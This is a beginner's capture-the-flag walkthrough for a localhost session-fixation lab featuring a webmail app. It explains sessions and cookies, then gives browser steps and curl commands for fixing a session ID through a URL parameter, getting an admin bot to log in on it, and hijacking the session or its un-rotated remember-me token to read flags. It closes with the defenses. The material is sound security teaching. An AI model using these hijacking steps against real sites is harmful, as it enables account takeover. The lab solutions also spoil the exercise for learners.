# Lab 02 — Session Fixation · Beginner's Walkthrough

No prior experience needed. We'll explain sessions, cookies, and the attack idea from
scratch, then solve every level in the browser *and* the terminal.

---

## 1. First, what is a "session"?

When you log into a website, the server needs to remember "this visitor is logged in"
across every page you click. It does that with a **session**:

1. The server gives your browser a random **session ID** stored in a **cookie** (e.g.
   `SESSIONID=8f3a...`).
2. Your browser sends that cookie on every request.
3. The server keeps a note: "session `8f3a...` = logged in as Alice."

So the session ID is like a **coat-check ticket**: whoever holds the ticket gets the coat.

## 2. What is session fixation?

Normally *the server* creates your session ID. This site has a bug: it lets **the URL**
set your session ID (e.g. visiting `?SESSIONID=xyz` makes your cookie `SESSIONID=xyz`).

That means an attacker can **choose the ticket number in advance**, hand that same
ticket to the victim, wait for the victim to log in (which "attaches the coat" to that
ticket), and then — because the attacker *also* holds that ticket number — walk up and
claim the coat. The attacker "fixed" the session ID ahead of time. Hence **session
fixation**.

In this lab the victim is the **admin**, simulated by a built-in **bot**. You:
1. Pick a session ID you control.
2. Get the admin bot to log in while using *your* session ID.
3. Reuse that session ID yourself → you're now the admin → read the flag.

> **Flag** = the `FLAG{...}` string you submit in ZAP-LABS to score.

---

## 3. Set up

1. Launch the **Session Fixation** lab, note the port (e.g. `34123`), click
   **open target ↗**. It's a webmail app called "MailBox".
2. Replace `PORT` below with your number. Terminal steps use `curl` (a command-line web
   client — see Lab 01's guide if it's new to you).

**The pieces you'll interact with:**
- `GET /` and `GET /welcome` — normal pages. **These are where the bug lives**: they will
  copy `?SESSIONID=` from the URL into your cookie (the "fixation sink").
- The **"Share a page with the admin"** box on the login page → the admin bot opens your
  link and logs in. (In the terminal this is `POST /api/report` with a `url`.)
- `GET /api/session` — tells you if you're logged in and, if you're the admin, returns
  the flag.

The two cookies that matter: **`SESSIONID`** (the session) and **`RMEMBER`** (the
"keep me signed in" / remember-me token).

---

## 4. Low level — the URL sets your session on *any* page

### The plan
1. Choose a session ID, e.g. `attacker123` (any letters/numbers).
2. Send the admin a link that fixes that session ID.
3. The bot visits it (gets `SESSIONID=attacker123`) and logs in — now the server thinks
   `attacker123` is the admin.
4. You visit with `SESSIONID=attacker123` → you're the admin → grab the flag.

### Browser way
1. Open your DevTools (F12) → **Application → Cookies** so you can watch cookies.
2. Visit `http://localhost:PORT/?SESSIONID=attacker123`. Notice your `SESSIONID`
   cookie is now `attacker123` — the URL set it (that's the bug).
3. On the login page, in **"Share a page with the admin"**, paste
   `http://localhost:PORT/?SESSIONID=attacker123` and click **Send**.
4. Wait a second (the bot logs in). Now reload the site — you're in the **Admin Inbox**,
   and the flag is in the locked "recovery key" message.

### Terminal way
```bash
BASE=http://localhost:PORT
TOK=attacker123

# 1) (optional) prove the sink works: this response sets SESSIONID=attacker123
curl -s -o /dev/null "$BASE/?SESSIONID=$TOK"

# 2) hand the fixed link to the admin bot; it visits and logs in on that session
curl -s -o /dev/null --data-urlencode "url=$BASE/?SESSIONID=$TOK" "$BASE/api/report"

# 3) reuse the session yourself (-b sends the cookie) and read the flag
curl -s -b "SESSIONID=$TOK" "$BASE/api/session"
# -> {"authed":true,"user":"admin@corp.local","flag":"FLAG{...}"}
```

**What just happened:** because the low level never *changes* the session ID when
someone logs in, the ticket you pre-picked (`attacker123`) is the exact ticket the
admin's login got attached to. You hold the same ticket → you're the admin.

---

## 5. Medium level — the URL only works on `/welcome`

Same bug, but the developers "hid" it: only the `/welcome` page copies `?SESSIONID=`
from the URL. The home page `/` no longer does. So just aim at `/welcome` instead.

```bash
TOK=attacker123
curl -s -o /dev/null "$BASE/welcome?SESSIONID=$TOK"                         # sink is here now
curl -s -o /dev/null --data-urlencode "url=$BASE/welcome?SESSIONID=$TOK" "$BASE/api/report"
curl -s -b "SESSIONID=$TOK" "$BASE/api/session"     # -> FLAG{...}
```

Browser: same as Low, but share the link `http://localhost:PORT/welcome?SESSIONID=attacker123`.

**Lesson:** moving a vulnerable feature to a less-obvious page is not a fix — you just
have to find the page. This is why testers probe *every* endpoint, not just the obvious one.

---

## 6. High level — the session is fixed on login, but "remember me" isn't

Now the site does the *right* thing for the main session: **when the admin logs in, the
server throws away the old session ID and makes a fresh one.** So fixing `SESSIONID`
alone fails — by the time you try to reuse `attacker123`, it's dead.

**But** there's a second token: the **"Keep me signed in" (`RMEMBER`)** cookie. The bug:
that remember-me token is created from your **pre-login, attacker-chosen** session ID and
is **never regenerated**. So fix the session as before; after the bot logs in with
"remember me", *the remember token equals the value you chose*. Ride `RMEMBER` instead.

```bash
TOK=attacker123
curl -s -o /dev/null "$BASE/welcome?SESSIONID=$TOK"                          # fix the pre-login id
curl -s -o /dev/null --data-urlencode "url=$BASE/welcome?SESSIONID=$TOK" "$BASE/api/report"

# SESSIONID=$TOK is now useless (it got regenerated at login).
# But the remember-me token RMEMBER equals $TOK and IS logged in as admin:
curl -s -b "RMEMBER=$TOK" "$BASE/api/session"       # -> FLAG{...}
```

> Tip: sending both cookies `-b "SESSIONID=$TOK; RMEMBER=$TOK"` also works — the
> remember token is what carries you.

**Lesson:** regenerating **one** credential at login isn't enough. **Every** value that
can log you in — including remember-me tokens — must be regenerated at the login boundary.
Miss one, and the fixation attack survives through it.

---

## 7. Impossible level — the full fix (no flag)

Here the session is regenerated on login **and** the remember-me token is a brand-new
**random** value the attacker can't predict or pre-set, protected with `HttpOnly` and
`SameSite=Strict`. Nothing you choose in advance survives the login, so there is no
ticket to steal → `GET /api/session` never shows you as admin → **no flag**. Not scored.

**Why it's secure — the defenses combined:**
- **Regenerate the session id on login** (and any privilege change).
- **Never derive persistent tokens from attacker-influenced input** — issue remember-me
  as fresh, random, server-generated secrets.
- **`HttpOnly`** (JavaScript can't read the cookie) + **`SameSite=Strict`** (other sites
  can't trigger it).

---

## 8. Recap / glossary

- **Session** — how a server remembers you're logged in, via a session ID.
- **Cookie** — where the session ID is stored in your browser and sent each request.
- **Session fixation** — attacker pre-sets the victim's session ID, then reuses it.
- **Sink** — the exact spot that trusts attacker input (here: pages that read
  `?SESSIONID=`).
- **Remember-me token (`RMEMBER`)** — a long-lived "keep me signed in" credential; on
  High it's the un-rotated weak spot.
- **Session regeneration** — issuing a new session ID at login; the core defense.
- **HttpOnly / SameSite** — cookie flags that harden it further.

**Scoring:** submit each level's `FLAG{...}` in ZAP-LABS; low + medium + high complete
the lab. Impossible is study-only.
